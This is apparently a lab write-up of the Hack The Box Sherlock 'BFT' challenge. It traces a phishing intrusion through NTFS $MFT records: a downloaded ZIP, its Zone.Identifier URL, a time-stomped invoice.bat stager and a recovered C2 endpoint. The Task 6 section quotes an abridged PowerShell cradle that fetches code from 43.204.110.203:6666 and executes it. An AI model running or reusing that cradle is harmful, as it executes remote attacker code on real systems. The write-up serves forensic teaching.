# BFT – Detailed investigation

**Challenge:** HTB Sherlock "BFT"  
**Category:** DFIR / NTFS file-system forensics (MFT analysis)  
**Difficulty:** Very Easy  
**Evidence:** `C/$MFT` — NTFS Master File Table of a compromised Windows workstation (~307 MB, 171,927 FILE records), provided inside `BFT.zip`  
**Source evidence:** Raw `$MFT` parsed directly; HTB achievement page for completion verification

[Back to repository index](../../../README.md)

## Scope

This report documents a detailed evidence examination of the HTB Sherlock BFT challenge. The only artefact provided is the NTFS `$MFT` of victim workstation user `simon.stark`. The scenario states that `simon.stark` was targeted on February 13 and downloaded a ZIP file from a link received by email. This report examines the `$MFT` record-by-record to answer the six Sherlock questions:

1. What ZIP file was downloaded from the email link?
2. What is the full Host URL (Zone.Identifier) the ZIP was downloaded from?
3. What is the full path and name of the malicious file that executed code and connected to C2?
4. What is the `$Created0x30` timestamp of that file?
5. What is the hex byte offset of the malicious file's MFT record?
6. What C2 IP and port are recovered from the malicious stager's MFT-resident content?

All findings are derived from direct parsing of the raw `$MFT`. No challenge archives, credentials, flags, or the MFT binary are stored in this repository. The batch stager's behaviour is described without reproducing its full contents, and the C2 IP:port is published only as an observed indicator of compromise.

## Evidence inventory

| Evidence category | Artefact / location | Size | Encoding / format | Status |
|---|---|---|---|---|
| NTFS Master File Table | `C/$MFT` (inside `BFT.zip`) | 322,437,120 bytes | Raw NTFS MFT (binary) | Parsed (metadata only) |
| MFT FILE records | 171,927 in-use records | — | 1,024-byte records | Parsed |
| Initial ZIP record | `Stage-20240213T093324Z-001.zip`, entry 75191 | 930 bytes | NTFS record + attrs | Parsed |
| ZIP Zone.Identifier ADS | `Stage-20240213T093324Z-001.zip:Zone.Identifier` | 220 bytes | `[ZoneTransfer]` text | Parsed |
| Malicious file record | `invoice.bat`, entry 23436 | 286 bytes | NTFS record + attrs | Parsed (resident) |
| Stager `$DATA` | Resident `$DATA` of `invoice.bat` | 286 bytes | Batch script text | Parsed (behaviour described only) |

`BFT.zip` was extracted using the password supplied with the Sherlock download. No raw challenge evidence is stored in this repository.

## Methodology

1. Extracted `C/$MFT` from `BFT.zip` using the Sherlock-supplied extraction password.
2. Parsed the raw `$MFT` byte stream: the file is divided into 1,024-byte FILE records; a record's byte offset = its entry number × 1,024.
3. For each in-use record, read the `$STANDARD_INFORMATION` attribute (type `0x10`) and `$FILE_NAME` attribute (type `0x30`), capturing timestamps (created, modified, MFT-changed, accessed), file name, parent reference, allocated size, real size, and flags.
4. Reconstructed full paths by walking each record's parent reference back to the volume root.
5. Read alternate data streams (attribute type `0x80`), including `Zone.Identifier`, and recovered their resident contents.
6. Identified MFT-resident files (non-resident flag clear; data stored inside the record) and recovered `invoice.bat`'s resident `$DATA`.
7. Compared `$STANDARD_INFORMATION` (0x10) vs `$FILE_NAME` (0x30) timestamps to detect time stomping.
8. Attributed each finding to a specific MFT record / attribute / offset with a confidence label.
9. Did not execute, extract, or publish the challenge archive, the batch script's full contents, or any flag.

## Key findings

### Challenge completion

| Item | Finding | Source | Confidence |
|---|---|---|---|
| Challenge solved | BFT Sherlock solved by user `0rionpax` | HTB achievement page | High |
| Sherlock rank | #4974 | HTB achievement page | High |
| Solve date | 27 Dec 2026 | HTB achievement page | High |
| XP earned | 165 | HTB achievement page | High |

### Task 1 — Initial downloaded ZIP

| Item | Finding | Source | Confidence |
|---|---|---|---|
| ZIP file name | `Stage-20240213T093324Z-001.zip` | MFT entry 75191 (offset `0x496DC00`) | High |
| ZIP size | 930 bytes | MFT `$FILE_NAME` attribute | High |
| ZIP created on disk | 2024-02-13 16:34:40.587 UTC | MFT `$FILE_NAME` created (0x30) | High |
| ZIP location | `C:\Users\simon.stark\Downloads\` | MFT path reconstruction | High |

### Task 2 — Download origin (Zone.Identifier)

| Item | Finding | Source | Confidence |
|---|---|---|---|
| ZoneId | 3 (internet) | MFT `Zone.Identifier` ADS | High |
| HostUrl | `https://storage.googleapis.com/drive-bulk-export-anonymous/20240213T093324.039Z/4133399871716478688/a40aecd0-1cf3-4f88-b55a-e1eb5e5f983c?authuser` | MFT `Zone.Identifier` ADS | High |

### Task 3 — Malicious file

| Item | Finding | Source | Confidence |
|---|---|---|---|
| File path | `C:\Users\simon.stark\Downloads\Stage-20240213T093324Z-001\Stage\invoice\invoices\invoice.bat` | MFT entry 23436 (offset `0x16E3000`) | High |
| File size | 286 bytes | MFT `$FILE_NAME` attribute | High |
| File type | Batch script (stager) | MFT-resident `$DATA` | High |

### Task 4 — Creation timestamp (`$Created0x30`)

| Item | Finding | Source | Confidence |
|---|---|---|---|
| `$Created0x30` | 2024-02-13 16:38:39.934 UTC | MFT `$FILE_NAME` created (0x30) | High |
| `$STANDARD_INFORMATION` created | 2024-02-13 17:23:16 UTC | MFT `$STANDARD_INFORMATION` created (0x10) | High (inconsistent → time stomp) |

### Task 5 — MFT record offset

| Item | Finding | Source | Confidence |
|---|---|---|---|
| MFT entry | 23436 | MFT record number | High |
| Hex offset | `0x16E3000` | entry 23436 × 1,024 | High |

### Task 6 — C2 recovery

| Item | Finding | Source | Confidence |
|---|---|---|---|
| C2 IP | `43.204.110.203` | MFT-resident `$DATA` of `invoice.bat` | High |
| C2 port | `6666` | MFT-resident `$DATA` of `invoice.bat` | High |
| Stager behaviour | PowerShell cradle beacons to C2, then self-deletes | MFT-resident `$DATA` of `invoice.bat` | High |

## Evidence walkthrough

### Task 1 — Identifying the downloaded ZIP

Filtering MFT records for `.zip` files under `simon.stark`'s Downloads directory that were created on 2024-02-13 returns a single archive: `Stage-20240213T093324Z-001.zip` (MFT entry 75191, offset `0x496DC00`, 930 bytes). Its `$FILE_NAME` created timestamp is `2024-02-13 16:34:40 UTC`, consistent with the scenario's February 13 date. The filename follows a Google-Drive bulk-export naming pattern (`Stage-<date>T<time>Z-001`), consistent with an emailed download link.

### Task 2 — Recovering the download source

The ZIP record carries a `Zone.Identifier` alternate data stream (attribute `0x80`, Mark-of-the-Web):

```
[ZoneTransfer]
ZoneId=3
HostUrl=https://storage.googleapis.com/drive-bulk-export-anonymous/20240213T093324.039Z/4133399871716478688/a40aecd0-1cf3-4f88-b55a-e1eb5e5f983c?authuser
```

`ZoneId=3` confirms the file originated from the internet. `HostUrl` is the download source — a Google Cloud Storage bulk-export URL — a high-value IOC for email-gateway and proxy hunting.

### Task 3 — Identifying the malicious file

Tracing the archive's extracted contents in the MFT reveals a nested structure under `...\Downloads\Stage-20240213T093324Z-001\Stage\invoice\invoices\`: `invoices.zip` and `invoice.bat`. An `invoice`-named batch script in a doubly-nested folder is a classic phishing lure; a `.bat` executes commands when opened. Task 6 confirms `invoice.bat` as the stager.

Full path:
`C:\Users\simon.stark\Downloads\Stage-20240213T093324Z-001\Stage\invoice\invoices\invoice.bat`

### Task 4 — Creation timestamp

The `$FILE_NAME` attribute (0x30) is kernel-maintained and harder to forge than `$STANDARD_INFORMATION` (0x10). The `$FILE_NAME` created timestamp for `invoice.bat` — the `$Created0x30` value — is `2024-02-13 16:38:39 UTC` (more precisely `16:38:39.934 UTC`). This is the reliable on-disk creation time.

### Task 5 — MFT record offset

Each MFT record is 1,024 bytes. `invoice.bat` is MFT entry 23436, so its byte offset in `$MFT` is `23,436 × 1,024 = 23,998,464 = 0x16E3000`.

### Task 6 — Recovering the C2 endpoint

`invoice.bat` is 286 bytes, well under the ~1 KB slack of a single MFT record, so it is MFT-resident: its content is stored inside its own record's `$DATA` attribute rather than in external clusters. Reading record 23436 at offset `0x16E3000` recovers a batch stager that launches a hidden PowerShell cradle (`powershell.exe -nol -w 1 -nop -ep bypass … iwr('http://43.204.110.203:6666/…') -UseBasicParsing|iex`) and then deletes itself. The C2 endpoint recovered from the resident content is `43.204.110.203:6666` — a bare IP on a high port, consistent with C2 beaconing.

## Time-stomping analysis

`invoice.bat`'s `$STANDARD_INFORMATION` created timestamp (`0x10`) is `2024-02-13 17:23:16 UTC`, which is *later* than its `$FILE_NAME` created timestamp (`0x30`, `16:38:39 UTC`). Under normal NTFS operation, the `$STANDARD_INFORMATION` created time cannot post-date the `$FILE_NAME` created time, so the `0x10` timestamps were altered — a time-stomping anti-forensic technique (MITRE ATT&CK T1070.006). The kernel-maintained `$FILE_NAME` (0x30) value (`16:38:39 UTC`) is the trustworthy creation time and is reported as `$Created0x30`.

## MITRE ATT&CK mapping

| Technique | Name | Evidence / rationale | Confidence |
|---|---|---|---|
| T1566 | Phishing | Email link delivering `Stage-20240213T093324Z-001.zip` (Zone.Identifier HostUrl) | High |
| T1204 | User Execution | `invoice.bat` batch stager executed by the user | High |
| T1059.001 | Command and Scripting Interpreter: PowerShell | Stager invokes `powershell.exe -ep bypass … \| iex` | High |
| T1070.006 | Indicator Removal on Host: Timestomping | SI created (0x10, 17:23:16) later than FN created (0x30, 16:38:39) | High |
| T1071 | Application Layer Protocol | C2 beacon to `43.204.110.203:6666` | High |

Beacon execution and payload delivery are inferred from the stager's resident content; no process-execution or network logs were available to confirm a live connection, so no technique beyond those directly evidenced is asserted.

## Limitations

- Findings are limited to what the `$MFT` preserves. No process-execution, Sysmon, event-log, or network-capture evidence was available, so a live C2 connection cannot be confirmed — only the stager's resident content.
- The exact moment `invoice.bat` was executed is not directly recorded by the MFT; only its creation (`2024-02-13 16:38:39 UTC`) and resident content are established.
- The challenge extraction password and any challenge flag are intentionally omitted.
- The MFT binary and the batch stager's full contents are not stored in this repository.
- All timestamps are UTC as stored in the MFT; no timezone normalization was performed.
- Completion details (rank, XP, solve date) are attributed to the HTB achievement page, not re-derived from the MFT.

## Conclusion

BFT demonstrates that the NTFS `$MFT` alone can reconstruct an intrusion chain: delivery (phishing ZIP via a Google Cloud Storage bulk-export link), staging (nested archive extraction under `Downloads\Stage\...\invoice\invoices\`), execution (PowerShell cradle stager), time stomping (0x10 vs 0x30 discrepancy), and C2 (`43.204.110.203:6666`). The `$FILE_NAME` (0x30) timestamps proved the reliable creation source after `$STANDARD_INFORMATION` tampering was detected. BFT was completed by user `0rionpax` (Sherlock rank #4974, 165 XP, 27 Dec 2026) per the HTB achievement page.

## References

- Hack The Box Sherlock: BFT — completed lab; challenge evidence remains subject to HTB's sharing rules
- HTB Achievement (sherlock, user `0rionpax`): https://labs.hackthebox.com/achievement/sherlock/3656184/633
- MFTECmd / Timeline Explorer (Eric Zimmerman): https://ericzimmerman.github.io/
- Microsoft — NTFS Master File Table (MFT): https://learn.microsoft.com/windows/win32/fileio/master-file-table
- Mark-of-the-Web / Zone.Identifier: https://learn.microsoft.com/openspecs/windows_protocols/ms-fscc/
- MITRE ATT&CK: T1566 (Phishing), T1204 (User Execution), T1059.001 (PowerShell), T1070.006 (Timestomping), T1071 (Application Layer Protocol): https://attack.mitre.org/

[Back to top](#bft-detailed-investigation)
